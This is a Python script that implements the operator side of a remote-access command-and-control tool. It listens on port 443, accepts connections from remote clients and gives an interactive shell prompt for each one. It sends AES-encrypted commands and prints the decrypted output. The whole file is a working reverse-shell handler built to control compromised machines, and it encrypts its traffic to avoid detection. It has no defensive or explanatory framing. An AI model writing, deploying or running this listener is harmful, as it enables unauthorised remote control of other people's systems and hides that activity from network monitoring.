import socket
import threading
import sys
import base64
import os
import json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes

KEY = b'12345678901234567890123456789012' # Hardcoded for now, 32 bytes for AES-256
PORT = 443

class Listener:
    def __init__(self, ip, port):
        self.ip = ip
        self.port = port
        self.connections = []

    def start_listener(self):
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind((self.ip, self.port))
            self.server.listen(10)
            print(f"[*] Listening on {self.ip}:{self.port}")
            self.accept_connections()
        except Exception as e:
            print(f"[-] Error binding: {str(e)}")

    def accept_connections(self):
        while True:
            client, addr = self.server.accept()
            print(f"[+] Connection established from {addr[0]}:{addr[1]}")
            self.connections.append(client)
            client_thread = threading.Thread(target=self.handle_client, args=(client, addr))
            client_thread.start()

    def encrypt_data(self, data):
        iv = get_random_bytes(16)
        cipher = AES.new(KEY, AES.MODE_CBC, iv)
        encrypted_data = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
        return base64.b64encode(iv + encrypted_data).decode('utf-8')

    def decrypt_data(self, enc_data):
        raw_data = base64.b64decode(enc_data)
        iv = raw_data[:16]
        cipher = AES.new(KEY, AES.MODE_CBC, iv)
        decrypted_data = unpad(cipher.decrypt(raw_data[16:]), AES.block_size)
        return decrypted_data.decode('utf-8')

    def handle_client(self, client, addr):
        while True:
            try:
                command = input(f"Shell {addr[0]}> ")
                if not command:
                    continue
                enc_cmd = self.encrypt_data(command)
                client.send(enc_cmd.encode('utf-8'))

                if command.lower() == 'exit':
                    client.close()
                    self.connections.remove(client)
                    break

                enc_response = client.recv(4096).decode('utf-8')
                response = self.decrypt_data(enc_response)
                print(response)
            except Exception as e:
                print(f"[-] Connection lost: {str(e)}")
                client.close()
                if client in self.connections:
                    self.connections.remove(client)
                break

if __name__ == '__main__':
    listener = Listener('0.0.0.0', PORT)
    listener.start_listener()
